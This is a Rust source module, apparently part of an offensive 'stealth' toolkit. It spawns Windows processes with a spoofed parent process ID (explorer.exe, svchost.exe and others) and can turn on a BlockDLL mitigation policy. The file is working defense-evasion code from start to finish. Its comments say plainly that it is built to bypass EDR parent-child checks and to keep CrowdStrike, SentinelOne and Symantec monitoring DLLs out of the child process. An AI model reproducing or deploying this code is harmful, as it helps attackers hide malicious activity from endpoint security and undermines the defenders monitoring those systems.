#![allow(dead_code, unused_imports, unused_variables, unused_comparisons)]
//! PPID Spoofing Module
//! 
//! This module allows spawning processes with a fake Parent Process ID (PPID).
//! Makes child processes appear to have been started by a legitimate process
//! like explorer.exe or svchost.exe, bypassing EDR parent-child relationship checks.
//!
//! # Techniques
//! - STARTUPINFOEX with PROC_THREAD_ATTRIBUTE_PARENT_PROCESS
//! - Creates process under fake parent
//!
//! # Usage
//! ```rust
//! use crate::stealth::ppid_spoofer;
//! 
//! // Spawn notepad under explorer.exe
//! ppid_spoofer::spawn_under_parent("C:\\Windows\\notepad.exe", "explorer.exe");
//! ```
//!
//! # Why PPID Spoofing?
//! EDRs monitor process creation and check parent-child relationships.
//! A PowerShell spawned by an unknown binary is suspicious.
//! A PowerShell spawned by explorer.exe is normal.

#![allow(non_snake_case)]
#![allow(non_camel_case_types)]

use log::info;

#[cfg(target_os = "windows")]
use std::ffi::CString;
#[cfg(target_os = "windows")]
use std::mem::{size_of, zeroed};

#[cfg(target_os = "windows")]
use winapi::{
    shared::minwindef::{DWORD, LPVOID, FALSE},
    um::{
        errhandlingapi::GetLastError,
        handleapi::CloseHandle,
        heapapi::{GetProcessHeap, HeapAlloc, HeapFree},
        processthreadsapi::{
            CreateProcessA, OpenProcess, InitializeProcThreadAttributeList,
            UpdateProcThreadAttribute, DeleteProcThreadAttributeList,
            GetProcessId,
            PROCESS_INFORMATION, STARTUPINFOA,
        },
        tlhelp32::{
            CreateToolhelp32Snapshot, Process32First, Process32Next,
            PROCESSENTRY32, TH32CS_SNAPPROCESS,
        },
        winbase::CREATE_NO_WINDOW,
        winnt::{
            PROCESS_CREATE_PROCESS, PROCESS_QUERY_INFORMATION,
            HANDLE, HEAP_ZERO_MEMORY,
        },
    },
};

/// Result of PPID spoofing operation
#[derive(Debug, Clone)]
pub enum SpoofResult {
    /// Successfully spawned process with spoofed PPID
    Success { pid: u32, spoofed_parent: String },
    /// Failed to find parent process
    ParentNotFound(String),
    /// Failed to create process
    CreateProcessFailed(String),
    /// Not supported on this platform
    NotSupported,
}

/// Common legitimate parent processes to spoof
pub const LEGITIMATE_PARENTS: &[&str] = &[
    "explorer.exe",     // Most common - user shell
    "svchost.exe",      // Service host - very common
    "RuntimeBroker.exe", // Windows runtime
    "sihost.exe",       // Shell infrastructure host
    "taskhostw.exe",    // Task host window
];

/// PPID Spoofer
pub struct PpidSpoofer {
    /// Parent process name to spoof
    parent_name: String,
    /// Parent process handle
    parent_handle: Option<usize>,
    /// Parent PID
    parent_pid: u32,
}

impl PpidSpoofer {
    /// Create new PPID spoofer with specified parent
    #[cfg(target_os = "windows")]
    pub fn new(parent_name: &str) -> Result<Self, String> {
        let parent_pid = Self::find_process_by_name(parent_name)?;
        
        unsafe {
            let parent_handle = OpenProcess(
                PROCESS_CREATE_PROCESS | PROCESS_QUERY_INFORMATION,
                FALSE,
                parent_pid,
            );
            
            if parent_handle.is_null() {
                return Err(format!("Failed to open parent process: {}", GetLastError()));
            }
            
            Ok(Self {
                parent_name: parent_name.to_string(),
                parent_handle: Some(parent_handle as usize),
                parent_pid,
            })
        }
    }

    /// Create spoofer with best available parent
    #[cfg(target_os = "windows")]
    pub fn auto() -> Result<Self, String> {
        for parent in LEGITIMATE_PARENTS.iter() {
            match Self::new(parent) {
                Ok(spoofer) => {
                    info!("[PPID] Using {} (PID: {}) as parent", parent, spoofer.parent_pid);
                    return Ok(spoofer);
                }
                Err(_) => continue,
            }
        }
        Err("No suitable parent process found".to_string())
    }

    /// Find process by name and return its PID
    #[cfg(target_os = "windows")]
    fn find_process_by_name(name: &str) -> Result<u32, String> {
        unsafe {
            let snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
            if snapshot.is_null() {
                return Err("Failed to create process snapshot".to_string());
            }

            let mut entry: PROCESSENTRY32 = zeroed();
            entry.dwSize = size_of::<PROCESSENTRY32>() as DWORD;

            if Process32First(snapshot, &mut entry) == FALSE {
                CloseHandle(snapshot);
                return Err("Failed to get first process".to_string());
            }

            let name_lower = name.to_lowercase();
            
            loop {
                let proc_name = std::ffi::CStr::from_ptr(entry.szExeFile.as_ptr())
                    .to_string_lossy()
                    .to_lowercase();
                
                if proc_name == name_lower {
                    CloseHandle(snapshot);
                    return Ok(entry.th32ProcessID);
                }

                if Process32Next(snapshot, &mut entry) == FALSE {
                    break;
                }
            }

            CloseHandle(snapshot);
            Err(format!("Process '{}' not found", name))
        }
    }

    /// Spawn a process with spoofed parent
    #[cfg(target_os = "windows")]
    pub fn spawn(&self, command: &str) -> SpoofResult {
        self.spawn_with_options(command, false)
    }
    
    /// Spawn a process with spoofed parent and optional BlockDLL enforcement
    /// 
    /// When `block_dlls` is true, sets PROCESS_CREATION_MITIGATION_POLICY_BLOCK_NON_MICROSOFT_BINARIES_ALWAYS_ON
    /// on the spawned process. This prevents ANY non-Microsoft-signed DLL from loading,
    /// which effectively blocks EDR userland hooks (CrowdStrike, SentinelOne, etc.)
    /// from injecting their monitoring DLLs into our child process.
    ///
    /// Detection impact:
    ///   - CrowdStrike csagent.dll → BLOCKED
    ///   - SentinelOne SentinelAgent.dll → BLOCKED
    ///   - Symantec ccSvcHst.dll → BLOCKED
    ///   - Only ntdll, kernel32, kernelbase etc. load → clean process
    #[cfg(target_os = "windows")]
    pub fn spawn_with_options(&self, command: &str, block_dlls: bool) -> SpoofResult {
        use std::ptr::null_mut;
        
        unsafe {
            let parent_handle = match self.parent_handle {
                Some(h) => h as HANDLE,
                None => return SpoofResult::ParentNotFound("No parent handle".to_string()),
            };

            // Extended startup info size
            const PROC_THREAD_ATTRIBUTE_PARENT_PROCESS: usize = 0x00020000;
            const PROC_THREAD_ATTRIBUTE_MITIGATION_POLICY: usize = 0x00020007;
            
            // BlockDLL mitigation policy flag
            // PROCESS_CREATION_MITIGATION_POLICY_BLOCK_NON_MICROSOFT_BINARIES_ALWAYS_ON
            const BLOCK_NON_MICROSOFT_BINARIES_ALWAYS_ON: u64 = 0x100000000000;
            
            // Number of attributes: 1 (parent only) or 2 (parent + blockdll)
            let attr_count: u32 = if block_dlls { 2 } else { 1 };
            
            // Calculate attribute list size
            let mut attr_size: usize = 0;
            InitializeProcThreadAttributeList(null_mut(), attr_count, 0, &mut attr_size);
            
            // Allocate attribute list using Windows heap
            let heap = GetProcessHeap();
            let attr_list = HeapAlloc(heap, HEAP_ZERO_MEMORY, attr_size) as *mut winapi::um::processthreadsapi::PROC_THREAD_ATTRIBUTE_LIST;
            if attr_list.is_null() {
                return SpoofResult::CreateProcessFailed("Failed to allocate attribute list".to_string());
            }

            // Initialize attribute list
            if InitializeProcThreadAttributeList(attr_list, attr_count, 0, &mut attr_size) == FALSE {
                HeapFree(heap, 0, attr_list as LPVOID);
                return SpoofResult::CreateProcessFailed(format!("InitializeProcThreadAttributeList failed: {}", GetLastError()));
            }

            // Attribute 1: Set parent process (PPID spoofing)
            let mut parent_handle_ptr = parent_handle;
            if UpdateProcThreadAttribute(
                attr_list,
                0,
                PROC_THREAD_ATTRIBUTE_PARENT_PROCESS,
                &mut parent_handle_ptr as *mut _ as LPVOID,
                size_of::<HANDLE>(),
                null_mut(),
                null_mut(),
            ) == FALSE {
                DeleteProcThreadAttributeList(attr_list);
                HeapFree(heap, 0, attr_list as LPVOID);
                return SpoofResult::CreateProcessFailed(format!("UpdateProcThreadAttribute (parent) failed: {}", GetLastError()));
            }
            
            // Attribute 2: BlockDLL mitigation policy (optional)
            let mut mitigation_policy: u64 = BLOCK_NON_MICROSOFT_BINARIES_ALWAYS_ON;
            if block_dlls {
                if UpdateProcThreadAttribute(
                    attr_list,
                    0,
                    PROC_THREAD_ATTRIBUTE_MITIGATION_POLICY,
                    &mut mitigation_policy as *mut _ as LPVOID,
                    size_of::<u64>(),
                    null_mut(),
                    null_mut(),
                ) == FALSE {
                    info!("[PPID] BlockDLL mitigation policy set failed: {} (continuing without)", GetLastError());
                    // Non-fatal — continue without BlockDLL
                } else {
                    info!("[PPID] BlockDLL enabled — non-Microsoft DLLs will be blocked");
                }
            }

            // Prepare STARTUPINFOEXA
            #[repr(C)]
            struct STARTUPINFOEXA {
                StartupInfo: STARTUPINFOA,
                lpAttributeList: *mut winapi::um::processthreadsapi::PROC_THREAD_ATTRIBUTE_LIST,
            }

            let mut startup_info: STARTUPINFOEXA = zeroed();
            startup_info.StartupInfo.cb = size_of::<STARTUPINFOEXA>() as DWORD;
            startup_info.lpAttributeList = attr_list;

            let mut process_info: PROCESS_INFORMATION = zeroed();
            
            let command_cstr = CString::new(command).unwrap();
            let mut command_bytes = command_cstr.into_bytes_with_nul();

            // EXTENDED_STARTUPINFO_PRESENT = 0x00080000
            const EXTENDED_STARTUPINFO_PRESENT: DWORD = 0x00080000;

            let result = CreateProcessA(
                null_mut(),
                command_bytes.as_mut_ptr() as *mut i8,
                null_mut(),
                null_mut(),
                FALSE,
                CREATE_NO_WINDOW | EXTENDED_STARTUPINFO_PRESENT,
                null_mut(),
                null_mut(),
                &mut startup_info.StartupInfo,
                &mut process_info,
            );

            // Cleanup
            DeleteProcThreadAttributeList(attr_list);
            HeapFree(heap, 0, attr_list as LPVOID);

            if result == FALSE {
                return SpoofResult::CreateProcessFailed(format!("CreateProcess failed: {}", GetLastError()));
            }

            let child_pid = GetProcessId(process_info.hProcess);

            // Close handles
            CloseHandle(process_info.hProcess);
            CloseHandle(process_info.hThread);

            let blockdll_str = if block_dlls { " [BlockDLL]" } else { "" };
            info!("[PPID] ✓ Spawned '{}' (PID: {}) under {} (PID: {}){}",
                command, child_pid, self.parent_name, self.parent_pid, blockdll_str);

            SpoofResult::Success {
                pid: child_pid,
                spoofed_parent: self.parent_name.clone(),
            }
        }
    }

    #[cfg(not(target_os = "windows"))]
    pub fn new(_parent_name: &str) -> Result<Self, String> {
        Err("PPID spoofing is Windows-only".to_string())
    }

    #[cfg(not(target_os = "windows"))]
    pub fn auto() -> Result<Self, String> {
        Err("PPID spoofing is Windows-only".to_string())
    }

    #[cfg(not(target_os = "windows"))]
    pub fn spawn(&self, _command: &str) -> SpoofResult {
        SpoofResult::NotSupported
    }
    
    #[cfg(not(target_os = "windows"))]
    pub fn spawn_with_options(&self, _command: &str, _block_dlls: bool) -> SpoofResult {
        SpoofResult::NotSupported
    }
}

impl Drop for PpidSpoofer {
    fn drop(&mut self) {
        #[cfg(target_os = "windows")]
        if let Some(handle) = self.parent_handle {
            unsafe {
                CloseHandle(handle as HANDLE);
            }
        }
    }
}

/// Spawn a process under a spoofed parent (convenience function)
pub fn spawn_under_parent(command: &str, parent_name: &str) -> SpoofResult {
    match PpidSpoofer::new(parent_name) {
        Ok(spoofer) => spoofer.spawn(command),
        Err(e) => SpoofResult::ParentNotFound(e),
    }
}

/// Spawn a process under explorer.exe (most common)
pub fn spawn_under_explorer(command: &str) -> SpoofResult {
    spawn_under_parent(command, "explorer.exe")
}

/// Spawn a process under the best available parent
pub fn spawn_stealth(command: &str) -> SpoofResult {
    match PpidSpoofer::auto() {
        Ok(spoofer) => spoofer.spawn(command),
        Err(e) => SpoofResult::ParentNotFound(e),
    }
}

/// Spawn a process with PPID spoofing + BlockDLL enforcement
/// 
/// This is the most OPSEC-safe spawn method:
///   1. Spoofs parent to legitimate process (explorer.exe etc.)
///   2. Blocks all non-Microsoft DLLs from loading (kills EDR hooks)
///
/// Use this for sensitive operations where EDR monitoring must be avoided.
pub fn spawn_stealth_blockdll(command: &str) -> SpoofResult {
    match PpidSpoofer::auto() {
        Ok(spoofer) => spoofer.spawn_with_options(command, true),
        Err(e) => SpoofResult::ParentNotFound(e),
    }
}

/// Get list of running legitimate parent processes
#[cfg(target_os = "windows")]
pub fn get_available_parents() -> Vec<(String, u32)> {
    let mut available = Vec::new();
    
    for parent in LEGITIMATE_PARENTS.iter() {
        if let Ok(pid) = PpidSpoofer::find_process_by_name(parent) {
            available.push((parent.to_string(), pid));
        }
    }
    
    available
}

#[cfg(not(target_os = "windows"))]
pub fn get_available_parents() -> Vec<(String, u32)> {
    Vec::new()
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn test_legitimate_parents() {
        assert!(LEGITIMATE_PARENTS.contains(&"explorer.exe"));
        assert!(LEGITIMATE_PARENTS.contains(&"svchost.exe"));
    }
}
